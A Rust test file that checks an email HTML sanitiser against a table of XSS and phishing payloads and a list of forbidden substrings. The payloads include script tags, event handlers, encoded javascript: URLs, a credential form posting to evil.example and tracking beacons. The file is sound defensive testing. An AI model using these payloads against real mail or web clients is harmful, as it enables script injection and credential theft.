//! HTML sanitisation against a hostile corpus.
//!
//! Every payload below is a shape that has been used against a real mail
//! client or webmail UI. The property under test is uniform and absolute:
//! **after sanitisation the output contains no executable construct, no
//! event handler, no dangerous URL scheme and no remote load.**
//!
//! The corpus is a table rather than a test per payload so that adding a new
//! attack shape is one line, and so a regression names the exact payload that
//! got through.

#![allow(
    clippy::expect_used,
    clippy::unwrap_used,
    clippy::panic,
    clippy::indexing_slicing
)]

use tp_mail::mime::sanitize::{Profile, Sanitizer, to_text};

/// Substrings that must never appear in sanitised output, in any casing.
const FORBIDDEN: &[&str] = &[
    "<script",
    "</script",
    "javascript:",
    "vbscript:",
    "data:text/html",
    "onerror",
    "onload",
    "onclick",
    "onmouseover",
    "onfocus",
    "onanimationstart",
    "onbegin",
    "onpageshow",
    "<iframe",
    "<object",
    "<embed",
    "<form",
    "<svg",
    "<math",
    "<base",
    "<meta",
    "<link",
    "srcdoc",
    "formaction",
    "expression(",
    "-moz-binding",
    "@import",
    "<applet",
    "<frame",
    "<template",
    "<noscript",
];

/// What "safe" means for a given payload.
///
/// Most payloads must vanish entirely. A few — the ones that exploit HTML's
/// error recovery to smuggle a tag past a *regex-based* filter — end up as
/// escaped text after a real parser is done with them. Escaped text is inert
/// and is the correct outcome: the message did contain those characters, and
/// showing them is what a mail client does. Distinguishing the two in the table
/// keeps the strong assertion strong everywhere it applies.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Expect {
    /// The payload must be gone, text and all.
    Removed,
    /// The payload may survive as HTML-escaped, inert text.
    InertText,
}

/// The corpus: `(name, payload, expectation)`.
const CORPUS: &[(&str, &str, Expect)] = &[
    ("bare script", "<script>alert(1)</script>", Expect::Removed),
    (
        "script with attributes",
        r#"<script type="text/javascript" src="https://evil.example/x.js"></script>"#,
        Expect::Removed,
    ),
    (
        "uppercase script",
        "<SCRIPT>alert(1)</SCRIPT>",
        Expect::Removed,
    ),
    (
        "mixed-case script",
        "<ScRiPt>alert(1)</sCrIpT>",
        Expect::Removed,
    ),
    (
        "nested script",
        "<scr<script>ipt>alert(1)</script>",
        Expect::InertText,
    ),
    (
        "img onerror",
        r#"<img src=x onerror="alert(1)">"#,
        Expect::Removed,
    ),
    (
        "img onerror unquoted",
        "<img src=x onerror=alert(1)>",
        Expect::Removed,
    ),
    (
        "body onload",
        r#"<body onload="alert(1)">hi</body>"#,
        Expect::Removed,
    ),
    ("svg onload", "<svg onload=alert(1)></svg>", Expect::Removed),
    (
        "svg animate",
        r#"<svg><animate onbegin="alert(1)" attributeName="x"></svg>"#,
        Expect::Removed,
    ),
    (
        "details ontoggle",
        r#"<details open ontoggle="alert(1)"><summary>x</summary></details>"#,
        Expect::Removed,
    ),
    (
        "input onfocus autofocus",
        r#"<input autofocus onfocus="alert(1)">"#,
        Expect::Removed,
    ),
    (
        "style animation",
        r#"<style>@keyframes x{}</style><p style="animation-name:x" onanimationstart="alert(1)">y</p>"#,
        Expect::Removed,
    ),
    (
        "javascript href",
        r#"<a href="javascript:alert(1)">x</a>"#,
        Expect::Removed,
    ),
    (
        "javascript href with tab",
        "<a href=\"java\tscript:alert(1)\">x</a>",
        Expect::Removed,
    ),
    (
        "javascript href with newline",
        "<a href=\"java\nscript:alert(1)\">x</a>",
        Expect::Removed,
    ),
    (
        "javascript href with NUL",
        "<a href=\"java\0script:alert(1)\">x</a>",
        Expect::Removed,
    ),
    (
        "javascript href entity-encoded",
        r#"<a href="&#106;avascript:alert(1)">x</a>"#,
        Expect::Removed,
    ),
    (
        "javascript href hex-encoded",
        r#"<a href="&#x6A;avascript:alert(1)">x</a>"#,
        Expect::Removed,
    ),
    (
        "vbscript href",
        r#"<a href="vbscript:msgbox(1)">x</a>"#,
        Expect::Removed,
    ),
    (
        "data html href",
        r#"<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>"#,
        Expect::Removed,
    ),
    (
        "data svg img",
        r#"<img src="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=">"#,
        Expect::Removed,
    ),
    (
        "file href",
        r#"<a href="file:///etc/passwd">x</a>"#,
        Expect::Removed,
    ),
    (
        "iframe javascript",
        r#"<iframe src="javascript:alert(1)"></iframe>"#,
        Expect::Removed,
    ),
    (
        "iframe srcdoc",
        r#"<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>"#,
        Expect::Removed,
    ),
    (
        "object data",
        r#"<object data="https://evil.example/x.swf"></object>"#,
        Expect::Removed,
    ),
    (
        "embed src",
        r#"<embed src="https://evil.example/x.swf">"#,
        Expect::Removed,
    ),
    (
        "credential form",
        r#"<form action="https://evil.example/steal"><input name="password" type="password"><input type="submit"></form>"#,
        Expect::Removed,
    ),
    (
        "base href hijack",
        r#"<base href="https://evil.example/"><a href="/login">login</a>"#,
        Expect::Removed,
    ),
    (
        "meta refresh",
        r#"<meta http-equiv="refresh" content="0;url=https://evil.example">"#,
        Expect::Removed,
    ),
    (
        "link stylesheet",
        r#"<link rel="stylesheet" href="https://evil.example/x.css">"#,
        Expect::Removed,
    ),
    (
        "css expression",
        r#"<p style="width:expression(alert(1))">x</p>"#,
        Expect::Removed,
    ),
    (
        "css expression with escape",
        r#"<p style="width:\65 xpression(alert(1))">x</p>"#,
        Expect::Removed,
    ),
    (
        "css moz-binding",
        r#"<p style="-moz-binding:url(https://evil.example/x.xml#xss)">x</p>"#,
        Expect::Removed,
    ),
    (
        "css behavior",
        r#"<p style="behavior:url(#default#time2)">x</p>"#,
        Expect::Removed,
    ),
    (
        "css background beacon",
        r#"<p style="background-image:url(https://track.example/p.gif)">x</p>"#,
        Expect::Removed,
    ),
    (
        "css import",
        r#"<p style="@import url(https://evil.example/x.css)">x</p>"#,
        Expect::Removed,
    ),
    (
        "conditional comment",
        "<!--[if IE]><script>alert(1)</script><![endif]-->",
        Expect::Removed,
    ),
    (
        "comment-hidden script",
        "<!-- <script>alert(1)</script> -->",
        Expect::Removed,
    ),
    (
        "noscript script",
        "<noscript><script>alert(1)</script></noscript>",
        Expect::Removed,
    ),
    (
        "template script",
        "<template><script>alert(1)</script></template>",
        Expect::Removed,
    ),
    (
        "math href",
        r#"<math><maction xlink:href="javascript:alert(1)">x</maction></math>"#,
        Expect::Removed,
    ),
    (
        "anchor ping",
        r#"<a href="https://example.com" ping="https://evil.example/track">x</a>"#,
        Expect::Removed,
    ),
    (
        "table background",
        r#"<table background="https://track.example/p.gif"><tr><td>x</td></tr></table>"#,
        Expect::Removed,
    ),
    (
        "img srcset",
        r#"<img srcset="https://track.example/1x.gif 1x, javascript:alert(1) 2x">"#,
        Expect::Removed,
    ),
    (
        "video poster",
        r#"<video poster="https://track.example/p.gif"><source src="https://evil.example/x.mp4"></video>"#,
        Expect::Removed,
    ),
    (
        "frameset",
        "<frameset><frame src=\"javascript:alert(1)\"></frameset>",
        Expect::Removed,
    ),
    (
        "applet",
        r#"<applet code="Evil.class" archive="https://evil.example/x.jar"></applet>"#,
        Expect::Removed,
    ),
    (
        // The link itself is legitimate — a stranger may link anywhere. What
        // must not survive is the `id`, which can shadow a global the UI reads.
        "dom clobbering",
        r#"<div id="app"></div><a id="config" href="https://example.com"></a>"#,
        Expect::Removed,
    ),
    (
        "unicode-obfuscated scheme",
        "<a href=\"\u{feff}javascript:alert(1)\">x</a>",
        Expect::Removed,
    ),
    (
        "protocol-relative image",
        r#"<img src="//track.example/p.gif">"#,
        Expect::Removed,
    ),
    (
        "relative link to our own admin",
        r#"<a href="/v1/api-keys">click for a free coffee</a>"#,
        Expect::Removed,
    ),
];

fn assert_clean(name: &str, html: &str, output: &str, expect: Expect) {
    let lower = output.to_ascii_lowercase();
    for needle in FORBIDDEN {
        assert!(
            !lower.contains(needle),
            "`{name}` produced `{needle}`\n  input:  {html}\n  output: {output}"
        );
    }
    if expect == Expect::Removed {
        assert!(
            !lower.contains("alert(1)"),
            "`{name}` left the payload intact\n  input:  {html}\n  output: {output}"
        );
    } else {
        // Inert is still only inert if nothing opens a tag around it.
        assert!(
            !output.contains('<'),
            "`{name}` was supposed to survive only as escaped text\n  output: {output}"
        );
    }
    assert!(
        !lower.contains("evil.example"),
        "`{name}` kept a link to the attacker's host\n  output: {output}"
    );
}

#[test]
fn the_safe_profile_neutralises_every_payload() {
    let sanitizer = Sanitizer::safe();
    for (name, html, expect) in CORPUS {
        let result = sanitizer.clean(html);
        assert_clean(name, html, &result.html, *expect);
        assert!(
            !result.html.contains("track.example"),
            "`{name}` kept a tracking host: {}",
            result.html
        );
    }
}

#[test]
fn the_rich_text_profile_neutralises_every_payload_too() {
    // The profile that allows a little inline CSS is the one most likely to
    // grow a hole, so it gets the same corpus and the same bar.
    let sanitizer = Sanitizer::new(Profile::RichText);
    for (name, html, expect) in CORPUS {
        let result = sanitizer.clean(html);
        assert_clean(name, html, &result.html, *expect);
    }
}

#[test]
fn the_remote_image_profile_neutralises_every_payload_too() {
    // Enabling remote images must widen exactly one thing: `<img src="https:">`.
    let sanitizer = Sanitizer::new(Profile::SafeWithRemoteImages);
    for (name, html, expect) in CORPUS {
        let result = sanitizer.clean(html);
        assert_clean(name, html, &result.html, *expect);
    }
}

#[test]
fn to_text_never_leaks_a_payload_either() {
    // The plain-text projection feeds reply matching and previews, and a
    // preview lands in a notification email.
    for (name, html, expect) in CORPUS {
        let text = to_text(html).to_ascii_lowercase();
        assert!(!text.contains("<script"), "`{name}`: {text}");
        assert!(
            !text.contains('<'),
            "`{name}` left markup in the text projection: {text}"
        );
        if *expect == Expect::Removed {
            assert!(!text.contains("alert(1)"), "`{name}`: {text}");
        }
    }
}

#[test]
fn ids_are_namespaced_so_a_message_cannot_shadow_a_global() {
    let out = Sanitizer::safe()
        .clean(r#"<div id="app"></div><a id="config" href="https://example.com">x</a>"#)
        .html;
    assert!(!out.contains("id=\"app\""), "{out}");
    assert!(!out.contains("id=\"config\""), "{out}");
    assert!(
        out.contains("https://example.com"),
        "the link itself is fine: {out}"
    );
}

#[test]
fn legitimate_formatting_survives() {
    // A sanitiser that removes everything passes every test above and is
    // useless. These are the constructs a real reply actually contains.
    let sanitizer = Sanitizer::safe();
    let html = concat!(
        "<p>Hi Amy,</p>",
        "<p>Thanks for reaching out. <strong>Thursday</strong> works — ",
        "here is <a href=\"https://calendly.com/lead/30min\">my calendar</a>.</p>",
        "<ul><li>10:00</li><li>14:00</li></ul>",
        "<blockquote>On Tue, Amy wrote:<br>Hello there.</blockquote>",
        "<table><tr><td>Cell</td></tr></table>"
    );
    let out = sanitizer.clean(html).html;
    for expected in [
        "Hi Amy",
        "<strong>",
        "https://calendly.com/lead/30min",
        "<ul>",
        "<li>",
        "<blockquote>",
        "<table>",
        "<br",
    ] {
        assert!(out.contains(expected), "lost `{expected}` from:\n{out}");
    }
    assert!(
        out.contains("noopener"),
        "outbound links must be rel-guarded"
    );
}

#[test]
fn malformed_and_adversarial_input_never_panics() {
    let sanitizer = Sanitizer::new(Profile::RichText);
    let mut cases: Vec<String> = vec![
        String::new(),
        "<".into(),
        ">".into(),
        "<<<<<<".into(),
        "<a href=".into(),
        "<div><span></div></span>".into(),
        "\u{0}\u{1}\u{2}\u{feff}".into(),
        "<!--".into(),
        "<![CDATA[<script>alert(1)</script>]]>".into(),
        "&#x0;&#0;&amp;#x6A;".into(),
    ];
    // Deep nesting: a recursive-descent sanitiser blows the stack here.
    cases.push("<div>".repeat(2000) + &"</div>".repeat(2000));
    // A very wide document.
    cases.push("<p>x</p>".repeat(20_000));
    // Unterminated attribute soup.
    cases.push("<img src=\"".to_owned() + &"a".repeat(100_000));

    for case in &cases {
        let result = sanitizer.clean(case);
        assert!(
            !result.html.to_ascii_lowercase().contains("<script"),
            "a malformed input produced a script tag"
        );
    }
}

#[test]
fn remote_images_are_counted_so_the_ui_can_offer_to_load_them() {
    let result = Sanitizer::safe().clean(concat!(
        r#"<p>hi</p>"#,
        r#"<img src="https://track.example/a.gif">"#,
        r#"<img src="https://cdn.example/logo.png">"#,
        r#"<img src="cid:embedded1">"#,
    ));
    assert!(
        result.blocked_remote_images >= 2,
        "the prompt needs a count: {result:?}"
    );
    assert!(!result.html.contains("track.example"));
}

#[test]
fn cid_images_survive_when_remote_images_are_enabled() {
    // `cid:` refers to a part of the message we already have. It makes no
    // network request and must not be treated as a remote load.
    let result = Sanitizer::new(Profile::SafeWithRemoteImages)
        .clean(r#"<img src="cid:embedded1" alt="logo">"#);
    assert!(
        result.html.contains("cid:embedded1") || result.html.contains("alt=\"logo\""),
        "an inline part should render: {}",
        result.html
    );
}

#[test]
fn the_same_input_always_produces_the_same_output() {
    // Sanitised HTML is stored and compared; a non-deterministic sanitiser
    // would make every stored message differ from its re-sanitised form.
    let sanitizer = Sanitizer::safe();
    let html = r#"<p class="x" id="y">Hi <a href="https://example.com">there</a></p>"#;
    let first = sanitizer.clean(html);
    let second = sanitizer.clean(html);
    assert_eq!(first, second);
}
